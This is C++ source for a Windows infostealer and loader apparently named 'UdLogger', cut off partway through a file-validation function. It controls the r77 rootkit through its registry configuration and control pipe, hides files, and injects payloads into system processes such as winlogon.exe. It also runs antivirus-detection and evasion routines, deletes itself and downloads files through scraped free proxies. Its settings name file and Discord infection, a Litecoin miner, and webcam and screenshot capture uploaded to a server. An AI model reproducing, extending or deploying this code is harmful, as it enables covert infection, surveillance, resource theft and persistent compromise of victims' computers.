#include <iostream>
#include <winsock2.h>
#include <windows.h>
#include <shellapi.h>
#include <ws2tcpip.h>
#include <cstdio>
#include <string>
#include <sstream>
#include <cstdlib>
#include <cctype>
#include "../Protection/SkCrypt.h"
#include <taskschd.h>
#include <wininet.h>
#include <random>
#include "../json/json.hpp"
#include "../Protection/lazy_importer.h"
#include "../Protection/callstack-spoofer.h"
#include <fstream>
#include <strsafe.h>
#include "../Protection/ParentProcess.h"
#include "../pe-memory/execution-types.h"
#include <thread>
#include <chrono>
#include <shlobj.h>
#include <combaseapi.h>
#include <shobjidl.h>
#include "entry.h"
#include <mutex>
#include <dxgi.h>
#include <algorithm>
#include <unordered_map>
#include <set>
#include "../Persistence/WinREPersistence.h"
#include "../Protection/AV_Evasion.h"
#include "../Protection/Advanced_Evasion.h"
#include <winrt/Windows.Foundation.h>
#include <winrt/Windows.Devices.Geolocation.h>
#include "../Protection/BatchObfuscator.h"
#include <regex>
#include "../WNetWrapper/wnetwrap.h"
#include <wintrust.h>
#include <softpub.h>
#include <aclapi.h>
#include <sddl.h>
#include <winsqlite/winsqlite3.h>

#define WINPE_IMPLEMENTATION
#define WINPE_NOASM
#include "../EXEInfector/winpe.h"
#include "../EXEInfector/winmemdll_shellcode.h"

#pragma comment(lib, "winsqlite3.lib")
#pragma comment(lib, "wintrust.lib")

#include <wscapi.h>
#pragma comment(lib, "Wscapi.lib")

using namespace winrt;
using namespace winrt::Windows::Devices::Geolocation;
using namespace winrt::Windows::Foundation;

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "dxgi.lib")
#pragma comment(lib, "windowsapp.lib")

#define _CRT_SECURE_NO_WARNINGS
#define _SILENCE_CXX17_CODECVT_HEADER_DEPRECATION_WARNING
#define NDEBUG
#define _CONSOLE

namespace fs = std::filesystem;

auto UdLoggerAuthentication = std::string();
auto UdLoggerAccessKey = skCrypt("UDLOGGERJAOJEO");
auto UdLoggerURL = std::string();
auto UdLoggerBuildId = std::string();

// API helper functions
struct UdLoggerSettings {
    bool infect_cpp_sdk;
    bool infect_imgui_files;
    bool survive_windows_resets;
    bool infect_python_files;
    bool infect_nodejs_files;
    bool infect_powershell_files;
    bool infect_git_hooks;
    bool infect_zip_files;
    bool infect_lnk_files;
    bool infect_discord;
    bool stub_miner_litecoin;
    std::string litecoin_address;
};

UdLoggerSettings g_UdLoggerSettings = { false, false, false, false, false, false, false, false, false, false, false, "" };

// Forward declarations for capture functions
__forceinline std::string CaptureScreenshot();
__forceinline std::string CaptureWebcam();
__forceinline void UploadCaptureToServer(const std::string& imageData, const std::string& captureType);

#ifdef _DEBUG
#include <fstream>
#include <iomanip>
#include <ctime>

// Debug logging functions
void DebugLog(const std::string& message) {
    std::cout << message << std::endl;
    std::cout.flush(); // Ensure immediate output

    std::ofstream logFile("payload_debug.log", std::ios::app);
    if (logFile.is_open()) {
        auto now = std::time(nullptr);
        auto tm = *std::localtime(&now);
        logFile << "[" << std::put_time(&tm, "%Y-%m-%d %H:%M:%S") << "] " << message << std::endl;
        logFile.flush(); // Ensure immediate write
        logFile.close();
    }
}

void DebugLogError(const std::string& function, const std::string& error) {
    DebugLog("ERROR in " + function + ": " + error);
}

void DebugLogSuccess(const std::string& function, const std::string& details = "") {
    DebugLog("SUCCESS in " + function + (details.empty() ? "" : ": " + details));
}

void DebugLogInfo(const std::string& info) {
    DebugLog("INFO: " + info);
}

#define DEBUG_LOG(msg) DebugLog(msg)
#define DEBUG_LOG_ERROR(func, err) DebugLogError(func, err)
#define DEBUG_LOG_SUCCESS(func, details) DebugLogSuccess(func, details)
#define DEBUG_LOG_INFO(info) DebugLogInfo(info)
#else
#define DEBUG_LOG(msg)
#define DEBUG_LOG_ERROR(func, err)
#define DEBUG_LOG_SUCCESS(func, details)
#define DEBUG_LOG_INFO(info)
#endif
#pragma comment(linker, "/manifestdependency:\"type='win32' name='Microsoft.Windows.Common-Controls' version='6.0.0.0' processorArchitecture='*' publicKeyToken='6595b64144ccf1df' language='*'\"")

#define _sizeof(object) ((sizeof(object) / sizeof(object[0])) - 1)

__forceinline std::string GenerateRandomFileName(bool RootkitFile);

__forceinline void HideFile(std::string filePath) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    // Add delay before file operations
    AVEvasion::RandomSleep(50, 25);

    // Use less suspicious attributes (just hidden, not system)
    DWORD attributes = FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM;
    LI_FN(SetFileAttributesA)(filePath.c_str(), attributes);

    // Scramble memory after operation
    AdvancedEvasion::ScrambleMemoryProtection(&attributes, sizeof(DWORD));

    JUNK_CODE(INT_MAX);
}

ExecutionTypeBases* PEExecution;
class RegistryKey {
public:
    RegistryKey() {}

    ~RegistryKey() {

    }

    void CreateRegistryKey(HKEY key, wstring path, wstring name)
    {
        HKEY hKey;
        if (RegOpenKeyExW(key, path.c_str(), 0, KEY_ALL_ACCESS, &hKey) == ERROR_SUCCESS && hKey != NULL)
        {
            HKEY hKeyResult;
            RegCreateKeyW(hKey, name.c_str(), &hKeyResult);
            RegCloseKey(hKey);
        }
    }
    void DeleteRegistryKey(HKEY key, wstring path, wstring name)
    {
        HKEY hKey;
        if (RegOpenKeyExW(key, path.c_str(), 0, KEY_ALL_ACCESS, &hKey) == ERROR_SUCCESS && hKey != NULL)
        {
            RegDeleteKeyW(hKey, name.c_str());
            RegCloseKey(hKey);
        }
    }
    void SetRegistryValue(HKEY key, wstring path, wstring name, wstring value)
    {
        HKEY hKey;
        if (RegOpenKeyExW(key, path.c_str(), 0, KEY_ALL_ACCESS, &hKey) == ERROR_SUCCESS && hKey != NULL)
        {
            RegSetValueExW(hKey, name.c_str(), 0, REG_SZ, (BYTE*)value.c_str(), ((DWORD)wcslen(value.c_str()) + 1) * sizeof(wchar_t));
            RegCloseKey(hKey);
        }
    }
    wstring GetRegistryValue(HKEY key, wstring path, wstring name) {
        HKEY hKey;
        wstring value = L"";

        if (RegOpenKeyExW(key, path.c_str(), 0, KEY_READ, &hKey) == ERROR_SUCCESS && hKey != NULL) {
            DWORD dataSize = 0;
            DWORD type = 0;

            if (RegQueryValueExW(hKey, name.c_str(), nullptr, &type, nullptr, &dataSize) == ERROR_SUCCESS && type == REG_SZ) {
                wchar_t* buffer = new wchar_t[dataSize / sizeof(wchar_t)];
                if (RegQueryValueExW(hKey, name.c_str(), nullptr, nullptr, (BYTE*)buffer, &dataSize) == ERROR_SUCCESS) {
                    value = buffer;
                }
                delete[] buffer;
            }

            RegCloseKey(hKey);
        }

        return value;
    }
};
RegistryKey Registry;

class CRootkit {
private:
    std::vector<std::wstring> ProcessNames;
    std::vector<std::wstring> Paths;
    std::vector<std::wstring> StartupNames;

    std::wstring GenerateRandomWString(size_t length) {
        static const std::wstring chars =
            L"abcdefghijklmnopqrstuvwxyz"
            L"ABCDEFGHIJKLMNOPQRSTUVWXYZ"
            L"0123456789";

        static thread_local std::mt19937 rng{ std::random_device{}() };
        static std::uniform_int_distribution<size_t> dist(0, chars.size() - 1);

        std::wstring result;
        result.reserve(length);

        for (size_t i = 0; i < length; i++) {
            result.push_back(chars[dist(rng)]);
        }

        return result;
    }
public:
    void AddProcessName(std::wstring ProcessName) {
        ProcessNames.push_back(ProcessName);
    }
    void AddPath(std::wstring ProcessName) {
        Paths.push_back(ProcessName);
    }
    void AddStartup(std::wstring StartupName) {
        StartupNames.push_back(StartupName);
    }
    void Finish() {
        for (auto& StartupName : StartupNames) {
            auto RegistryPath = E(L"SOFTWARE\\$77config\\startup");
            Registry.CreateRegistryKey(HKEY_LOCAL_MACHINE, E(L"SOFTWARE").decrypt(), E(L"$77config").decrypt());
            Registry.CreateRegistryKey(HKEY_LOCAL_MACHINE, E(L"SOFTWARE\\$77config").decrypt(), E(L"startup").decrypt());

            Registry.SetRegistryValue(HKEY_LOCAL_MACHINE, RegistryPath.decrypt(), this->GenerateRandomWString(12), StartupName);
            RegistryPath.encrypt();
        }

        for (auto& ProcessName : ProcessNames) {
            auto RegistryPath = E(L"SOFTWARE\\$77config\\process_names");
            Registry.CreateRegistryKey(HKEY_LOCAL_MACHINE, E(L"SOFTWARE").decrypt(), E(L"$77config").decrypt());
            Registry.CreateRegistryKey(HKEY_LOCAL_MACHINE, E(L"SOFTWARE\\$77config").decrypt(), E(L"process_names").decrypt());

            Registry.SetRegistryValue(HKEY_LOCAL_MACHINE, RegistryPath.decrypt(), this->GenerateRandomWString(12), ProcessName);
            RegistryPath.encrypt();
        }

        for (auto& Path : Paths) {
            HideFile(std::string(Path.begin(), Path.end()));
            auto RegistryPath = E(L"SOFTWARE\\$77config\\paths");
            Registry.CreateRegistryKey(HKEY_LOCAL_MACHINE, E(L"SOFTWARE").decrypt(), E(L"$77config").decrypt());
            Registry.CreateRegistryKey(HKEY_LOCAL_MACHINE, E(L"SOFTWARE\\$77config").decrypt(), E(L"paths").decrypt());

            Registry.SetRegistryValue(HKEY_LOCAL_MACHINE, RegistryPath.decrypt(), this->GenerateRandomWString(12), Path);
            RegistryPath.encrypt();
        }

        StartupNames.clear();
        ProcessNames.clear();
        Paths.clear();
    }
};

CRootkit Rootkit;

bool RanAsAdminResult = false;

#pragma comment(lib, "taskschd.lib")
#pragma comment(lib, "comsupp.lib")
#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shlwapi.lib")

#define CURL_STATICLIB 

#define SELFREMOVE TEXT(E("cmd.exe /C ping 1.1.1.1 -n 1 -w 3000 > Nul & Del /f /q \"%s\""))

std::wstring ConvertToWideString(const std::string& str) {
    std::wstring_convert<std::codecvt_utf8_utf16<wchar_t>> converter;
    return converter.from_bytes(str);
}

__forceinline auto selfdelete() -> void
{
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    //TCHAR szModuleName[MAX_PATH];
    //TCHAR szCmd[2 * MAX_PATH];
    //STARTUPINFO si = { 0 };
    //PROCESS_INFORMATION pi = { 0 };

    //GetModuleFileName(NULL, szModuleName, MAX_PATH);



    //StringCbPrintf(szCmd, 2 * MAX_PATH, E(L"cmd.exe /C ping 1.1.1.1 -n 1 -w 3000 > Nul & Del /f /q \"%s\""), szModuleName);

    //if (!CreateProcess(NULL, szCmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi))

    //    CloseHandle(pi.hThread);
    //CloseHandle(pi.hProcess);
    JUNK_CODE(INT_MAX);
}

bool CheckWIFIConnection() {
    DEBUG_LOG_INFO("Starting network connectivity check (WinINet only)...");

    // --- Step 1: Check if any network is connected ---
    DWORD flags = 0;
    if (!InternetGetConnectedState(&flags, 0)) {
        DEBUG_LOG_ERROR("CheckWIFIConnection", "No active network connection detected");
        return false;
    }

    if (flags & INTERNET_CONNECTION_OFFLINE) {
        DEBUG_LOG_ERROR("CheckWIFIConnection", "System reports offline state");
        return false;
    }

    return InternetCheckConnectionW(skCrypt(L"http://www.google.com"), FLAG_ICC_FORCE_CONNECTION, 0);
}

__forceinline int custom_compare(const char* X, const char* Y)
{
    while (*X && *Y) {
        if (*X != *Y) {
            return 0;
        }
        X++;
        Y++;
    }

    return (*Y == '\0');
}


__forceinline const char* custom_strstr(const char* X, const char* Y)
{
    while (*X != '\0') {
        if ((*X == *Y) && custom_compare(X, Y)) {
            return X;
        }
        X++;
    }
    return NULL;
}

bool IsAntiVirusInstalled(std::string DefenderType) {
    auto command = E("wmic /namespace:\\\\root\\SecurityCenter2 path AntiVirusProduct get displayName");
    FILE* pipe = _popen(command.decrypt(), E("r")); command.encrypt(); command.clear();

    if (!pipe) {
        return false;
    }

    char buffer[128];
    std::string result = "";

    while (!feof(pipe)) {
        if (fgets(buffer, 128, pipe) != NULL)
            result += buffer;
    }

    _pclose(pipe);

    bool found = custom_strstr(result.c_str(), DefenderType.c_str()); result.clear();

    return found;
}

void no_exec(std::string command)
{
    command.insert(0, "/C ");

    SHELLEXECUTEINFOA ShExecInfo = { 0 };
    ShExecInfo.cbSize = sizeof(SHELLEXECUTEINFO);
    ShExecInfo.fMask = SEE_MASK_NOCLOSEPROCESS;
    ShExecInfo.hwnd = NULL;
    ShExecInfo.lpVerb = NULL;
    ShExecInfo.lpFile = "cmd.exe";
    ShExecInfo.lpParameters = command.c_str();
    ShExecInfo.lpDirectory = NULL;
    ShExecInfo.nShow = SW_HIDE;
    ShExecInfo.hInstApp = NULL;

    if ((ShellExecuteExA)(&ShExecInfo) == FALSE)
        WaitForSingleObject(ShExecInfo.hProcess, INFINITE);

    DWORD rv;
    GetExitCodeProcess(ShExecInfo.hProcess, &rv);
    CloseHandle(ShExecInfo.hProcess);
}

std::vector<unsigned char> GetCurrentExecutableBytes() {
    std::vector<unsigned char> FileData;

    char exePath[MAX_PATH];
    DWORD pathLen = GetModuleFileNameA(NULL, exePath, MAX_PATH);

    if (pathLen == 0) {
        return FileData;
    }

    std::ifstream file(exePath, std::ios::binary | std::ios::ate);

    if (!file.is_open()) {
        return FileData;
    }

    std::streamsize fileSize = file.tellg();
    file.seekg(0, std::ios::beg);

    FileData.resize(static_cast<size_t>(fileSize));

    if (!file.read(reinterpret_cast<char*>(FileData.data()), fileSize)) {
        FileData.clear();
        return FileData;
    }

    file.close();

    return FileData;
}

__forceinline std::string GetCurrentFilePath()
{
    SPOOF_FUNC;
    char path[MAX_PATH];
    DWORD result = LI_FN(GetModuleFileNameA).safe_cached()(NULL, path, MAX_PATH);
    return path;
}

class CRootkitPipe {
private:
    HANDLE PipeHandle;
    DWORD CONTROL_USER_SHELLEXEC = 0x3001;
    DWORD CONTROL_USER_RUNPE = 0x3002;
    DWORD CONTROL_USER_UNINSTALL = 0x1002;
public:
    bool IsLoaded() {
        auto PipeControl = E(L"\\\\.\\pipe\\$77control");
        PipeHandle = CreateFileW(PipeControl.decrypt(), GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);

        return PipeHandle != INVALID_HANDLE_VALUE;
    }

    bool Uninstall() {
        if (!IsLoaded()) {
            return false;
        }
        DWORD BytesWritten;
        WriteFile(PipeHandle, &CONTROL_USER_UNINSTALL, sizeof(DWORD), &BytesWritten, NULL);
        LI_FN(Sleep)(1000);
        return !this->IsLoaded();
    }

    void SendCommand(std::string command) {
        if (!IsLoaded()) {
            return;
        }

        auto ShellExecPath = E(L"cmd.exe");
        auto ShellExecCommandLine = L"/C \"" + ConvertToWideString(command) + L"\"";

        DWORD BytesWritten;
        WriteFile(PipeHandle, &CONTROL_USER_SHELLEXEC, sizeof(DWORD), &BytesWritten, NULL);
        WriteFile(PipeHandle, ShellExecPath.decrypt(), (lstrlenW(ShellExecPath.decrypt() + 1) * 2), &BytesWritten, NULL);
        WriteFile(PipeHandle, ShellExecCommandLine.c_str(), (lstrlenW(ShellExecCommandLine.c_str()) + 1) * 2, &BytesWritten, NULL);
    }

    bool RunPE(std::string PayloadPath) {
        if (!IsLoaded()) {
            return false;
        }

        // Use less suspicious target process
        // Randomly choose between legitimate system processes
        std::vector<std::string> targets = {
            "C:\\Windows\\System32\\dwm.exe",
            "C:\\Windows\\System32\\winlogon.exe",
            "C:\\Windows\\System32\\csrss.exe"
        };
        auto targetIndex = AVEvasion::GetRandomInt(0, targets.size() - 1);
        auto TargetPath = targets[targetIndex];

        std::ifstream file(PayloadPath, std::ios::binary | std::ios::ate);
        if (!file.is_open()) return false;

        std::streamsize PayloadSize = file.tellg();
        file.seekg(0, std::ios::beg);

        std::vector<char> payload(PayloadSize);
        if (!file.read(payload.data(), PayloadSize)) return false;

        // Convert to wide string
        std::wstring wideTargetPath(TargetPath.begin(), TargetPath.end());
        size_t TargetPathBytes = (wideTargetPath.length() + 1) * sizeof(wchar_t);
        size_t BufferSize = TargetPathBytes + sizeof(DWORD) + PayloadSize;

        std::vector<char> buffer(BufferSize);
        char* ptr = buffer.data();

        memcpy(ptr, wideTargetPath.c_str(), TargetPathBytes);
        ptr += TargetPathBytes;

        DWORD DwPayloadSize = static_cast<DWORD>(PayloadSize);
        memcpy(ptr, &DwPayloadSize, sizeof(DWORD));
        ptr += sizeof(DWORD);

        memcpy(ptr, payload.data(), PayloadSize);

        DWORD BytesWritten;
        if (!WriteFile(PipeHandle, buffer.data(), (DWORD)buffer.size(), &BytesWritten, nullptr)) {
            return false;
        }

        // Add delay after operation
        AVEvasion::OperationDelay();

        return true;
    }
} R77Pipe;


using json = nlohmann::json;

__forceinline std::string GetUsername() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    char username[256];
    DWORD size = 256;
    LI_FN(GetUserNameA)(username, &size);
    JUNK_CODE(INT_MAX);
    return username;
}

static __forceinline std::string GetUserComputerName() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    char computername[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = MAX_COMPUTERNAME_LENGTH + 1;
    LI_FN(GetComputerNameA)(computername, &size);
    JUNK_CODE(INT_MAX);
    return computername;
}

__forceinline std::string ReplaceAll(std::string subject, const std::string& search, const std::string& replace) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    size_t pos = 0;
    while ((pos = subject.find(search, pos)) != std::string::npos) {
        subject.replace(pos, search.length(), replace);
        pos += replace.length();
    }
    JUNK_CODE(INT_MAX);
    return subject;
}

__forceinline int GenerateRandomNumber(int min, int max) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    std::random_device rd;
    std::mt19937 gen(rd());

    std::uniform_int_distribution<> distribution(min, max);

    JUNK_CODE(INT_MAX);
    return distribution(gen);
}

__forceinline std::string DownloadURLContents(const std::string& url) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    std::string command = E("curl -s \"").decrypt() + url + E("\"").decrypt();
    FILE* pipe = _popen(command.c_str(), E("r")); command.clear();

    constexpr int BUFFER_SIZE = 128;
    char buffer[BUFFER_SIZE];
    std::string result;

    while (!feof(pipe)) {
        if (fgets(buffer, BUFFER_SIZE, pipe) != nullptr) {
            result += buffer;
        }
    }

    _pclose(pipe);

    JUNK_CODE(INT_MAX);

    return result;
}

// Proxy structure
struct ProxyInfo {
    std::string host;
    int port;
    bool valid;
};

// Get free proxy from API
__forceinline ProxyInfo GetFreeProxy() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    ProxyInfo proxy = { "", 0, false };

    DEBUG_LOG_INFO("Fetching free proxy from API...");

    // Try multiple proxy APIs
    std::vector<std::string> proxyApis = {
        skCrypt("https://raw.githubusercontent.com/monosans/proxy-list/refs/heads/main/proxies/http.txt").decrypt(),
    };

    for (const auto& apiUrl : proxyApis) {
        HINTERNET hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
        if (!hInternet) continue;

        DWORD timeout = 10000;
        InternetSetOptionA(hInternet, INTERNET_OPTION_CONNECT_TIMEOUT, &timeout, sizeof(timeout));
        InternetSetOptionA(hInternet, INTERNET_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));

        HINTERNET hUrl = InternetOpenUrlA(hInternet, apiUrl.c_str(), NULL, 0, INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD, 0);
        if (hUrl) {
            char buffer[8192];
            DWORD bytesRead = 0;
            std::string proxyList;

            while (InternetReadFile(hUrl, buffer, sizeof(buffer) - 1, &bytesRead) && bytesRead > 0) {
                buffer[bytesRead] = '\0';
                proxyList += buffer;
            }

            InternetCloseHandle(hUrl);
            InternetCloseHandle(hInternet);

            // Parse all proxies from the list
            if (!proxyList.empty()) {
                std::vector<std::string> validProxies;
                std::istringstream stream(proxyList);
                std::string line;

                while (std::getline(stream, line)) {
                    // Remove \r if present
                    line.erase(std::remove(line.begin(), line.end(), '\r'), line.end());

                    // Trim whitespace
                    line.erase(0, line.find_first_not_of(" \t\n\r"));
                    line.erase(line.find_last_not_of(" \t\n\r") + 1);

                    if (line.empty()) continue;

                    // Remove http:// or https:// prefix if present
                    if (line.find("http://") == 0) {
                        line = line.substr(7);
                    }
                    else if (line.find("https://") == 0) {
                        line = line.substr(8);
                    }

                    // Validate proxy format (IP:PORT)
                    size_t colonPos = line.find(':');
                    if (colonPos != std::string::npos && colonPos > 0 && colonPos < line.length() - 1) {
                        std::string host = line.substr(0, colonPos);
                        std::string portStr = line.substr(colonPos + 1);

                        // Trim whitespace from host and port
                        host.erase(0, host.find_first_not_of(" \t"));
                        host.erase(host.find_last_not_of(" \t") + 1);
                        portStr.erase(0, portStr.find_first_not_of(" \t"));
                        portStr.erase(portStr.find_last_not_of(" \t") + 1);

                        // Validate that port contains only digits
                        bool portValid = !portStr.empty();
                        for (char c : portStr) {
                            if (!std::isdigit(c)) {
                                portValid = false;
                                break;
                            }
                        }

                        if (!host.empty() && portValid && !portStr.empty()) {
                            try {
                                int port = std::stoi(portStr);
                                if (port > 0 && port < 65536) {
                                    // Reconstruct clean proxy string
                                    std::string cleanProxy = host + ":" + portStr;
                                    validProxies.push_back(cleanProxy);
                                }
                            }
                            catch (...) {
                                continue;
                            }
                        }
                    }
                }

                // Check if we have at least 5 proxies
                if (validProxies.size() >= 5) {
                    DEBUG_LOG_INFO("GetFreeProxy", "Found " + std::to_string(validProxies.size()) + " proxies, selecting random one...");

                    // Pick a random proxy
                    std::random_device rd;
                    std::mt19937 gen(rd());
                    std::uniform_int_distribution<size_t> dist(0, validProxies.size() - 1);
                    size_t randomIndex = dist(gen);
                    std::string selectedProxy = validProxies[randomIndex];

                    // Parse the selected proxy
                    size_t colonPos = selectedProxy.find(':');
                    if (colonPos != std::string::npos) {
                        proxy.host = selectedProxy.substr(0, colonPos);
                        try {
                            proxy.port = std::stoi(selectedProxy.substr(colonPos + 1));
                            proxy.valid = true;
                            DEBUG_LOG_SUCCESS("GetFreeProxy", "Selected random proxy: " + proxy.host + ":" + std::to_string(proxy.port) + " (from " + std::to_string(validProxies.size()) + " available)");
                            JUNK_CODE(INT_MAX);
                            return proxy;
                        }
                        catch (...) {
                            // Continue to next API
                        }
                    }
                }
                else {
                    DEBUG_LOG_INFO("GetFreeProxy", "Only found " + std::to_string(validProxies.size()) + " proxies (need at least 50), trying next API...");
                }
            }
        }
        else {
            InternetCloseHandle(hInternet);
        }
    }

    DEBUG_LOG_ERROR("GetFreeProxy", "Failed to get proxy from all APIs (no API returned at least 5 proxies)");
    JUNK_CODE(INT_MAX);
    return proxy;
}

// Download string with proxy support
__forceinline std::string DownloadStringWithProxy(const std::string& URL, const std::string& proxyHost, int proxyPort) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    DEBUG_LOG_INFO("DownloadStringWithProxy: Using proxy " + proxyHost + ":" + std::to_string(proxyPort) + " for: " + URL);

    std::vector<std::string> uaParts = {
        std::string("Mozilla/5.0"), " ", "(Windows", " ", "NT", " ", "10.0;", " ", "Win64;", " ", "x64)", " ",
        "AppleWebKit/537.36"
    };
    auto agent = AVEvasion::BuildString(uaParts);

    // Format proxy string
    std::string proxyStr = proxyHost + ":" + std::to_string(proxyPort);

    HINTERNET hInternet = InternetOpenA(agent.c_str(), INTERNET_OPEN_TYPE_PROXY, proxyStr.c_str(), NULL, 0);
    if (!hInternet) {
        DEBUG_LOG_ERROR("DownloadStringWithProxy", "InternetOpenA with proxy failed");
        JUNK_CODE(INT_MAX);
        return "";
    }

    DWORD timeout = 30000;
    InternetSetOptionA(hInternet, INTERNET_OPTION_CONNECT_TIMEOUT, &timeout, sizeof(timeout));
    InternetSetOptionA(hInternet, INTERNET_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));
    InternetSetOptionA(hInternet, INTERNET_OPTION_SEND_TIMEOUT, &timeout, sizeof(timeout));

    HINTERNET hUrl = InternetOpenUrlA(hInternet, URL.c_str(), NULL, 0, INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD, 0);
    if (!hUrl) {
        DEBUG_LOG_ERROR("DownloadStringWithProxy", "InternetOpenUrlA with proxy failed");
        InternetCloseHandle(hInternet);
        JUNK_CODE(INT_MAX);
        return "";
    }

    std::string result;
    char buffer[16384];
    DWORD bytesRead = 0;

    while (InternetReadFile(hUrl, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
        result.append(buffer, bytesRead);
    }

    InternetCloseHandle(hUrl);
    InternetCloseHandle(hInternet);

    if (!result.empty()) {
        DEBUG_LOG_SUCCESS("DownloadStringWithProxy", "Downloaded " + std::to_string(result.length()) + " bytes via proxy");
    }

    JUNK_CODE(INT_MAX);
    return result;
}

// Download file with proxy support
__forceinline bool DownloadFileWithProxy(const std::string& fileLink, const std::string& filePath, const std::string& proxyHost, int proxyPort) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    DEBUG_LOG_INFO("DownloadFileWithProxy: Using proxy " + proxyHost + ":" + std::to_string(proxyPort) + " for: " + fileLink);

    std::vector<std::string> uaParts = {
        std::string("Mozilla/5.0"), " ", "(Windows", " ", "NT", " ", "10.0;", " ", "Win64;", " ", "x64)", " ",
        "AppleWebKit/537.36"
    };
    std::string UserAgent = AVEvasion::BuildString(uaParts);

    std::string proxyStr = proxyHost + ":" + std::to_string(proxyPort);

    HINTERNET hInternet = InternetOpenA(UserAgent.c_str(), INTERNET_OPEN_TYPE_PROXY, proxyStr.c_str(), NULL, 0);
    if (!hInternet) {
        DEBUG_LOG_ERROR("DownloadFileWithProxy", "InternetOpenA with proxy failed");
        JUNK_CODE(INT_MAX);
        return false;
    }

    DWORD timeout = 300000;
    InternetSetOptionA(hInternet, INTERNET_OPTION_CONNECT_TIMEOUT, &timeout, sizeof(timeout));
    InternetSetOptionA(hInternet, INTERNET_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));
    InternetSetOptionA(hInternet, INTERNET_OPTION_SEND_TIMEOUT, &timeout, sizeof(timeout));

    HINTERNET hUrl = InternetOpenUrlA(hInternet, fileLink.c_str(), NULL, 0, INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD, 0);
    if (!hUrl) {
        DEBUG_LOG_ERROR("DownloadFileWithProxy", "InternetOpenUrlA with proxy failed");
        InternetCloseHandle(hInternet);
        JUNK_CODE(INT_MAX);
        return false;
    }

    HANDLE hFile = CreateFileA(filePath.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        DEBUG_LOG_ERROR("DownloadFileWithProxy", "Cannot create output file");
        InternetCloseHandle(hUrl);
        InternetCloseHandle(hInternet);
        JUNK_CODE(INT_MAX);
        return false;
    }

    DWORD totalBytes = 0;
    char buffer[8192];
    DWORD bytesRead;
    bool success = true;

    while (InternetReadFile(hUrl, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
        DWORD bytesWritten;
        if (!WriteFile(hFile, buffer, bytesRead, &bytesWritten, NULL)) {
            success = false;
            break;
        }
        totalBytes += bytesWritten;
    }

    CloseHandle(hFile);
    InternetCloseHandle(hUrl);
    InternetCloseHandle(hInternet);

    if (success && totalBytes > 1024) {
        DEBUG_LOG_SUCCESS("DownloadFileWithProxy", "Downloaded " + std::to_string(totalBytes) + " bytes via proxy");
        JUNK_CODE(INT_MAX);
        return true;
    }

    DEBUG_LOG_ERROR("DownloadFileWithProxy", "Download failed or file too small");
    JUNK_CODE(INT_MAX);
    return false;
}

bool ValidateDownloadedNonPEFile(const std::string& filePath) {
    DEBUG_LOG_INFO("Validating file: " + filePath);

    // Check if file exists
    HANDLE hFile = CreateFileA(filePath.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        DEBUG_LOG_ERROR("ValidateDownloadedNonPEFile", "File does not exist or cannot be opened: " + filePath);
        return false;
    }

    // Get file size
    LARGE_INTEGER fileSize;
    if (!GetFileSizeEx(hFile, &fileSize)) {
        DEBUG_LOG_ERROR("ValidateDownloadedNonPEFile", "Cannot get file size: " + filePath);
        CloseHandle(hFile);
        return false;
    }

    DEBUG_LOG_INFO("File size: " + std::to_string(fileSize.QuadPart) + " bytes");

    // Check minimum file size (PE files should be at least 1KB)
    if (fileSize.QuadPart < 1024) {
        DEBUG_LOG_ERROR("ValidateDownloadedNonPEFile", "File too small to be a valid executable: " + std::to_string(fileSize.QuadPart) + " bytes");
        CloseHandle(hFile);
        return false;
    }

    CloseHandle(hFile);

    DEBUG_LOG_SUCCESS("ValidateDownloadedNonPEFile", "File validation passed: " + filePath);
    return true;
}

bool ValidateDownloadedFile(const std::string& filePath) {
    DEBUG_LOG_INFO("Validating file: " + filePath);

    // Check if file exists
    HANDLE hFile = CreateFileA(filePath.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        DEBUG_LOG_ERROR("ValidateDownloadedFile", "File does not exist or cannot be opened: " + filePath);
        return false;
    }

    // Get file size
    LARGE_INTEGER fileSize;
    if (!GetFileSizeEx(hFile, &fileSize)) {
        DEBUG_LOG_ERROR("ValidateDownloadedFile", "Cannot get file size: " + filePath);
        CloseHandle(hFile);
        return false;
    }

    DEBUG_LOG_INFO("File size: " + std::to_string(fileSize.QuadPart) + " bytes");

    // Check minimum file size (PE files should be at least 1KB)
    if (fileSize.QuadPart < 1024) {
        DEBUG_LOG_ERROR("ValidateDownloadedFile", "File too small to be a valid executable: " + std::to_string(fileSize.QuadPart) + " bytes");
        CloseHandle(hFile);
        return false;
    }

    // Read and validate PE header
    DWORD bytesRead;
    BYTE peHeader[64];
    if (!ReadFile(hFile, peHeader, sizeof(peHeader), &bytesRead, NULL)) {
